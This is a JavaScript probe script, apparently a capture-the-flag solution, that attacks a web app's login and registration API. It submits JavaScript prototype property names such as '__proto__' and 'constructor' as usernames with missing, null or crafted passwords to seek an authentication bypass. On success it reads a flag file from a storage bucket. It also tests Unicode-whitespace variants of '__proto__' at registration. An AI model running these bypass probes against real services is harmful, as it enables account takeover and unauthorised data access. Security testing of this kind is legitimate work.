import { req } from './cli.mjs';

const B = 'blog-assets-1250000000';
const J = b => ({ method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(b) });
const code = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, 'TEXT'])[1];
const sidOf = r => (r.headers?.['set-cookie'] || '').match(/sid=([0-9a-f]+)/)?.[1];

const PROTO = ['__proto__', 'constructor', 'prototype', 'toString', 'valueOf', 'hasOwnProperty',
  '__defineGetter__', '__defineSetter__', '__lookupGetter__', '__lookupSetter__',
  'isPrototypeOf', 'propertyIsEnumerable', 'toLocaleString'];

// ---------- 1. login prototype names WITHOUT password -> does the check short-circuit? ----------
console.log('=== login proto-names, password omitted / null / empty ===');
const variants = [
  ['omit', b => { delete b.password; }],
  ['null', b => { b.password = null; }],
  ['empty', b => { b.password = ''; }],
  ['undef-key', b => { }],
];
for (const n of PROTO) {
  const out = [];
  // omit
  let r = await req('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: n }) });
  out.push(`omit=${r.status}`);
  let sid = sidOf(r);
  if (sid) {
    const me = await req('/api/me', { sid });
    const cos = await req(`/cos/${B}/flag-part2.txt`, { sid });
    out.push(`SID! me=${me.text.replace(/\s+/g, '')} cos=${cos.status}`);
  }
  // null
  r = await req('/api/login', J({ username: n, password: null }));
  out.push(`null=${r.status}`);
  sid = sidOf(r);
  if (sid) {
    const me = await req('/api/me', { sid });
    out.push(`SID! me=${me.text.replace(/\s+/g, '')}`);
  }
  console.log(`  ${n.padEnd(22)} ${out.join(' ')}`);
}

// ---------- 2. password value that equals undefined-ish strings ----------
console.log('\n=== login proto-names with "undefined"/"null"/object-ish passwords ===');
for (const n of ['__proto__', 'constructor', 'toString']) {
  for (const p of ['undefined', 'null', '[object Object]', 'function toString() { [native code] }', 'toString', 'constructor', '__proto__']) {
    const r = await req('/api/login', J({ username: n, password: p }));
    if (r.status !== 401) console.log(`  !! ${n} / ${JSON.stringify(p)} -> ${r.status} ${r.text.slice(0, 60)}`);
  }
  console.log(`  ${n}: done`);
}

// ---------- 3. register with exotic whitespace around __proto__ (trim semantics) ----------
console.log('\n=== exotic-whitespace __proto__ registration ===');
const ws = ['\u0020', '\u0009', '\u000b', '\u000c', '\u00a0', '\u1680', '\u2000', '\u2001', '\u2002', '\u2003',
  '\u2004', '\u2005', '\u2006', '\u2007', '\u2008', '\u2009', '\u200a', '\u2028', '\u2029', '\u202f', '\u205f', '\u3000', '\ufeff'];
for (const w of ws) {
  const r = await req('/api/register', J({ username: '__proto__' + w, password: 'Zz9!pass' }));
  const r2 = await req('/api/register', J({ username: w + '__proto__', password: 'Zz9!pass' }));
  console.log(`  U+${w.codePointAt(0).toString(16).toUpperCase().padStart(4, '0')}  suffix=${r.status} prefix=${r2.status}`);
}

// ---------- 4. min username length ----------
console.log('\n=== username length floor ===');
for (const u of ['a', 'ab', 'abc', 'a1', '11', '___']) {
  const r = await req('/api/register', J({ username: u, password: 'Zz9!pass' }));
  console.log(`  ${JSON.stringify(u).padEnd(8)} ${r.status} ${r.text.replace(/\s+/g, ' ').slice(0, 40)}`);
}
